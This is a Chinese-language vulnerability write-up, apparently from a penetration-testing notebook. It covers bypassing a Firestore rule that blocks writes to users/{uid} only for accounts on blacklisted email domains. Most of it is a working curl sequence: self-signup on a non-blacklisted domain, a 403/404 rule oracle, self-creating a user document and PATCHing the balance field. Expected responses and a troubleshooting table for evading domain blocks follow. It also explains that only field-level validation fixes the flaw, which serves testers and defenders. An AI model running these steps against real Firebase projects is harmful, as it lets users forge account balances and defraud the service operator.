# Firestore users 规则「按邮箱域黑名单」加固的绕过

## 背景
上一轮常报的 `users/{uid}` 自助改余额（见同库 firestore-rules-auth-user-self-field-write-balance-kyc-forge）
被「加固」后，规则的做法是**按邮箱域黑名单**而非字段级校验：
- `@example.com` 账号对 `users/{自己uid}` 一律 **403 PERMISSION_DENIED**，连文档不存在的新号也 403；
- 其它任何域（`.invalid`、目标自有域……）的账号 **放行**，且 `create` 也放行。

结果：换一个非黑名单域注册，就能把「自助改余额」能力原样恢复，还能顺手自建 users 文档。

## 适用条件（前置）
1. Firebase Auth 开放 Email/Password 自助注册；`apiKey` / `projectId` 从 `/__/firebase/init.json`
   或前端 bundle 的 `firebaseConfig` 现取（web apiKey 本身公开，别单独当漏洞报）。
2. 注册邮箱不能落在规则的封禁域里（常见就是各种 `@example.com`）；`.invalid` 通常可过。
3. 不需要邮箱验证、不需要管理员 role、不需要已有文档。

## 复现

```bash
PID='<projectId>'; KEY='<web apiKey>'
BASE="https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents"
MAIL="qa$(date +%s)@qa-check.invalid"     # 关键：换掉 @example.com
PASS='Passw0rd!123'

# 1) 自助注册 → localId + idToken
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$MAIL\",\"password\":\"$PASS\",\"returnSecureToken\":true}"
UID_='<localId>'; IDT='<idToken>'

# 2) 规则分类 oracle：404 = 放行但文档不存在；403 = 被规则拒
curl -sS -o /dev/null -w '%{http_code}\n' \
  "$BASE/users/$UID_?key=$KEY" -H "Authorization: Bearer $IDT"

# 3) 自建自身文档（role 只能写 client）
curl -sS -X POST "$BASE/users?documentId=$UID_&key=$KEY" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{"role":{"stringValue":"client"}}}'

# 4) 单字段改余额（不要整文档 PUT）
curl -sS -X PATCH "$BASE/users/$UID_?updateMask.fieldPaths=balance&key=$KEY" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{"balance":{"integerValue":"101"}}}'

# 5) 回读确认持久化，然后写回原值
curl -sS "$BASE/users/$UID_?key=$KEY" -H "Authorization: Bearer $IDT"
curl -sS -X PATCH "$BASE/users/$UID_?updateMask.fieldPaths=balance&key=$KEY" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{"balance":{"integerValue":"100"}}}'
```

实测回显（示例，值已换成中性值）：
- signUp → `200 {"localId":"<uid>","idToken":"eyJ..."}`
- 非黑名单域 GET `users/{uid}` → `404 {"error":{"code":404,"message":"Document ... not found.","status":"NOT_FOUND"}}`
- 黑名单域新号同路径 → `403 PERMISSION_DENIED`
- POST create → `200 {"name":".../users/<uid>","fields":{"role":{"stringValue":"client"}},"createTime":"..."}`
- PATCH balance → `200 {"fields":{"role":"client","balance":{"integerValue":"101"}}}`，GET 读回 101

## 判据
1. **域分类对照**（必须先做）：同一时刻、同一路径，黑名单域 → 403，非黑名单域 → 404
   （404 是「规则放行但文档不存在」，不是接口不存在；路径/括号写错会得到别的错误体）。
2. `POST users?documentId={uid}` → **200** 并带 `createTime`，说明 create 分支也放行。
3. `PATCH ...?updateMask.fieldPaths=balance` → **200**，回包字段值等于提交值，且 GET 读回同值
   = 自助余额伪造面存在（见血）。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 所有域都 403 | 规则已改成真正的字段级/全部收紧；或登录态无效（idToken 过期，重签） |
| 非黑名单域也 403 | 封禁是按域后缀/正则批量列的，继续换域（`.invalid`、目标自有域）做矩阵对照 |
| 404 但 POST create 也 404 | 路径写错：`databases/(default)` 的括号必须保留；`documentId` 是 query 参数 |
| PATCH 400 INVALID_ARGUMENT | 值类型不对：balance 用 `integerValue`/`doubleValue`，role 用 `stringValue` |
| create 403 且 role 写 admin | 预期——role 被规则钉死为 client（这是边界，不是失败） |
| GET users 集合（list）403 | 读面确实是收紧的，别把「读 403」当成写面也封了（读写走不同规则分支） |

## 边界（防止误报成大结论）
本绕过恢复的是 **自助改余额 / 自建自身文档**，不是提权：
- `PATCH role=admin` → 403；`create` 时直接写 `role=admin` → 403（只能 client）；
- `users` list、`users/{他人uid}`、`login_history`、`verifications`、`system_errors` 均 403。
- 社会工程面：不要用 `@example.com` 系（含 `mailinator`/`tempmail` 等被点名的测试域）注册后
  就宣布「已修复」，规则黑名单永远可以换个域绕过；判断标准应是**字段级校验是否存在**。